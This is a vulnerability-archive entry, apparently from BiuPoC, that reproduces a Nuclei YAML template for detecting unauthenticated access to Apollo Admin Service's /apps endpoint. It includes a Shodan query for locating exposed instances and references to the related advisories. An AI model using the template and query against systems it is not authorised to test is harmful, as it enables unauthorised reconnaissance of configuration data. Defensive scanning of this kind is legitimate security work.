---
title: 'apollo-adminservice-unauth: Apollo Admin Service - Unauthenticated Access'
cve: ''
severity: 中危
type: ''
vendor: ctrip
product: Apollo Admin Service
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apollo-adminservice-unauth.yaml
biupoc_url: https://poc.biu.life/ti/CCgH1wF6ahikM-2Y2lby2W80lQ9LxUwdocRtGJdLbur4SNWLizAxJn77Ttra6wLtNhI9n84gOjqyRMz7NPQOkeiwBdgNCxApYqS5iG9HZ_h81UAp
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apollo-adminservice-unauth.yaml
- https://github.com/ctripcorp/apollo/security/advisories/GHSA-xpmx-h7xq-xffh
- https://github.com/apolloconfig/apollo/issues/4684
- https://securitylab.github.com/advisories/GHSL-2022-121_GHSL-2022-123_Apolloconfig/
- https://mdr.skyeye.qianxin.com/forum/share/101
- https://blog.csdn.net/kiranet/article/details/116431400
- https://csirt.cynet.ac.cy/latest-alerts/bulletins/vulnerability-summary-for-the-week-of-september-7-2020/
---

# apollo-adminservice-unauth: Apollo Admin Service - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CCgH1wF6ahikM-2Y2lby2W80lQ9LxUwdocRtGJdLbur4SNWLizAxJn77Ttra6wLtNhI9n84gOjqyRMz7NPQOkeiwBdgNCxApYqS5iG9HZ_h81UAp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Apollo Admin Service
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ApolloAdminservice was able to be accessed without authentication.

## PoC

```yaml
id: apollo-adminservice-unauth

info:
  name: Apollo Admin Service - Unauthenticated Access
  author: j4vaovo
  severity: medium
  description: |
    ApolloAdminservice was able to be accessed without authentication.
  reference:
    - https://landgrey.me/blog/20/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
    cpe: cpe:2.3:a:ctrip:apollo:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"apollo-adminservice"
    product: apollo
    vendor: ctrip
  tags: misconfig,unauth,apollo,apolloadminservice,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/apps"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'appId'
          - 'orgName'
          - 'ownerName'
          - 'dataChangeCreatedBy'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b5014846d662d8216528d47bc5b1f0dfecbbbb6d146a004408c1d741ae79b2b7022100d3504f41e22e4711e98f65eaa9c35ff28af225d59739ac571539cf71d480f1ee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apollo-adminservice-unauth-apollo-admin-service-unauthenticated-access.yaml`](../../pocs/2025/2025_apollo-adminservice-unauth-apollo-admin-service-unauthenticated-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apollo-adminservice-unauth.yaml
- https://github.com/ctripcorp/apollo/security/advisories/GHSA-xpmx-h7xq-xffh
- https://github.com/apolloconfig/apollo/issues/4684
- https://securitylab.github.com/advisories/GHSL-2022-121_GHSL-2022-123_Apolloconfig/
- https://mdr.skyeye.qianxin.com/forum/share/101
- https://blog.csdn.net/kiranet/article/details/116431400
- https://csirt.cynet.ac.cy/latest-alerts/bulletins/vulnerability-summary-for-the-week-of-september-7-2020/
